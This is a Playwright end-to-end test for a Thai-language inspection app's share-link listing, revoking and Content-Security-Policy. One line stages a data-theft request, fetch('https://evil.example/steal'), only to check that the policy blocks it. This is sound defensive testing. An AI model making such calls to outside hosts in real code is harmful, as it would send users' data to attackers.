// Run: python3 -m http.server 8911 (repo root) & node tests/share.e2e.js [path]
// Security (031): share links listed in the send sheet and revoked there; the real client removes the file through the
// Storage API before it records the revoke; Content-Security-Policy blocks other hosts and nothing the app needs.
const fs = require('fs');
const { chromium } = require('playwright');
const { FAKE } = require('./online-mode.e2e.js');
const BASE = 'http://localhost:8911/' + (process.argv[2] || '');
const watchCsp = () => { window.__csp = []; document.addEventListener('securitypolicyviolation', e => window.__csp.push(e.effectiveDirective + ' ' + e.blockedURI)); };

(async () => {
  const browser = await chromium.launch();
  let pass = 0, fail = 0;
  const ok = (c, m) => { if (c) { pass++; console.log('  ✓', m); } else { fail++; console.log('  ✗', m); } };
  async function open(schema) {
    const ctx = await browser.newContext({ viewport: { width: 390, height: 844 } });
    await ctx.addInitScript(watchCsp);
    await ctx.addInitScript(v => {
      if (!sessionStorage.getItem('fakeS')) sessionStorage.setItem('fakeS', JSON.stringify({ insp: {}, items: {}, folders: {}, blobs: {}, events: [], calls: [], zones: ['ชั้น 1'] }));
      sessionStorage.setItem('fk-schema', String(v)); localStorage.setItem('qa-welcomed', '1');
    }, schema);
    await ctx.addInitScript(FAKE);
    const page = await ctx.newPage(), errs = []; page.on('pageerror', e => errs.push(e.message));
    await page.goto(BASE + 'index.html?mode=online', { waitUntil: 'networkidle' });
    const S = (f, a) => page.evaluate(f, a);
    const until = async (fn, arg, ms = 10000) => { const t = Date.now(); while (Date.now() - t < ms) { if (await S(fn, arg)) return true; await page.waitForTimeout(150); } return false; };
    await until(() => window.__qcApp && window.__qcApp.model().channels.some(c => c.name === 'ชั้น 1'));
    await S(() => { window.__fake.addShared('ish1', 'PM-9', window.__fake.HM); window.__fake.S.items['ish1.x1'].loc = 'ชั้น 1 · คาน B1'; window.__fake.fire(); window.__qcOnline.sync(); });
    await page.waitForTimeout(1500); await S(() => window.__qcApp.reload()); await page.waitForTimeout(800);
    const sheet = async () => { await S(() => { location.hash = '#/'; }); await page.waitForTimeout(300); await S(() => { location.hash = '#/reports/view/ish1'; });
      await page.locator('#qa-main button:has-text("ส่ง"), #qa-main button:has-text("แชร์")').first().click(); await page.waitForSelector('.qa-sheet button:has-text("สร้างลิงก์")'); await page.waitForTimeout(300); };
    return { ctx, page, errs, S, until, sheet };
  }
  const nRevoke = () => [...document.querySelectorAll('.qa-sheet button')].filter(b => /ยกเลิกลิงก์นี้/.test(b.textContent)).length;

  console.log('\n[links in the send sheet]');
  let A = await open(31);
  await A.sheet();
  ok(await A.S(nRevoke) === 0, 'no links yet: nothing listed');
  await A.page.click('.qa-sheet button:has-text("สร้างลิงก์")');
  ok(await A.until(() => { const i = document.querySelector('.qa-sheet input[aria-label="ลิงก์"]'); return i && /example\.test/.test(i.value); }, null, 20000), 'link created');
  ok(await A.until(n => [...document.querySelectorAll('.qa-sheet button')].filter(b => /ยกเลิกลิงก์นี้/.test(b.textContent)).length === n, 1), 'and listed at once with a revoke button');
  await A.page.keyboard.press('Escape'); await A.S(() => document.querySelectorAll('.qa-sheet').forEach(n => n.remove())); await A.sheet();
  ok(await A.S(nRevoke) === 1, 'still listed when the sheet is opened again');
  if (process.env.SHOT) await A.page.screenshot({ path: process.env.SHOT });
  await A.S(() => { window.__fakeRevokeFail = 1; }); await A.page.click('.qa-sheet button:has-text("ยกเลิกลิงก์นี้")'); await A.page.waitForTimeout(400);
  ok(await A.S(nRevoke) === 1 && await A.S(() => !window.__fake.S.w.shares[0].revoked_at && /ยกเลิกไม่สำเร็จ/.test(document.body.innerText)), 'no signal: says so and keeps the link in the list');
  await A.S(() => { window.__fakeRevokeFail = 0; }); await A.page.click('.qa-sheet button:has-text("ยกเลิกลิงก์นี้")');
  ok(await A.until(() => ![...document.querySelectorAll('.qa-sheet button')].some(b => /ยกเลิกลิงก์นี้|กำลังยกเลิก/.test(b.textContent))) && await A.S(() => !!window.__fake.S.w.shares[0].revoked_at), 'revoked: gone from the list');

  console.log('\n[Content-Security-Policy]');
  ok(await A.S(async () => (await (await fetch('data:image/png;base64,iVBORw0KGgo=')).blob()).size > 0), 'the app can still read its own embedded pictures (data:)');
  ok((await A.S(() => window.__csp)).length === 0, 'nothing the app did above was blocked ' + JSON.stringify(await A.S(() => window.__csp)));
  ok(await A.S(() => fetch('https://evil.example/steal').then(() => false, () => new Promise(r => setTimeout(() => r(window.__csp.some(x => /connect-src/.test(x))), 200)))), 'sending data to another host is blocked');
  ok(A.errs.length === 0, 'no page errors ' + A.errs.join(' | ')); await A.ctx.close();
  const head = f => fs.readFileSync(__dirname + '/../' + f, 'utf8');
  ok(['index.html', 'sign.html'].every(f => { const s = head(f), c = s.indexOf('http-equiv="Content-Security-Policy"'); return c > 0 && c < s.indexOf('<script'); }), 'both pages carry the policy before their first script');

  console.log('\n[server older than 031]');
  A = await open(30); await A.S(() => { window.__fake.S.w.shares = [{ id: 1, doc_id: 'ish1', path: 'x/y.pdf', created_at: new Date().toISOString() }]; }); await A.sheet();
  ok(await A.S(nRevoke) === 0, 'no revoke button that could not work'); await A.ctx.close();

  console.log('\n[real client: the file goes first, then the record]');
  const ctx = await browser.newContext(), page = await ctx.newPage(), calls = []; let storageDown = false;
  const uid = '00000000-0000-0000-0000-000000000002', b64 = o => Buffer.from(JSON.stringify(o)).toString('base64url'), exp = Math.floor(Date.now() / 1000) + 86400;
  await ctx.addInitScript(s => localStorage.setItem('qc-online-auth', s), JSON.stringify({ access_token: b64({ alg: 'HS256', typ: 'JWT' }) + '.' + b64({ sub: uid, exp, role: 'authenticated' }) + '.x', refresh_token: 'r', token_type: 'bearer', expires_in: 86400, expires_at: exp, user: { id: uid, email: 'a@example.com', user_metadata: {}, app_metadata: {}, aud: 'authenticated' } }));
  await page.route('https://*.supabase.co/**', r => {
    const q = r.request(), u = new URL(q.url()), h = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'access-control-allow-methods': '*' };
    const send = (status, o) => r.fulfill({ status, headers: h, contentType: 'application/json', body: JSON.stringify(o) });
    if (q.method() === 'OPTIONS') return r.fulfill({ status: 204, headers: h });
    if (u.pathname.startsWith('/storage/') && q.method() === 'DELETE') { calls.push('remove ' + q.postData()); return storageDown ? send(500, { message: 'down' }) : send(200, []); }
    if (u.pathname.endsWith('/rpc/revoke_share_link')) { calls.push('record ' + q.postData()); return send(200, true); }
    if (u.pathname.endsWith('/rpc/qc_schema')) return send(200, 31);
    return send(200, []);
  });
  await page.goto(BASE + 'index.html?mode=online', { waitUntil: 'load' }); await page.waitForFunction(() => window.__qcWS && window.__qcWS.revokeShare, null, { timeout: 15000 });
  await page.evaluate(() => window.__qcWS.revokeShare({ id: 7, path: 'u/i1-1.pdf' }));
  ok(calls.length === 2 && /^remove .*u\/i1-1\.pdf/.test(calls[0]) && /^record .*7/.test(calls[1]), 'Storage API remove → revoke_share_link (' + calls.join(' → ') + ')');
  calls.length = 0; storageDown = true;
  ok(await page.evaluate(() => window.__qcWS.revokeShare({ id: 7, path: 'u/i1-1.pdf' }).then(() => false, () => true)) && !calls.some(c => /^record/.test(c)), 'file not removed → not recorded, the app shows an error');

  console.log(`\n${pass} passed, ${fail} failed`); await browser.close(); process.exit(fail ? 1 : 0);
})().catch(e => { console.error('Error', e); process.exit(1); });
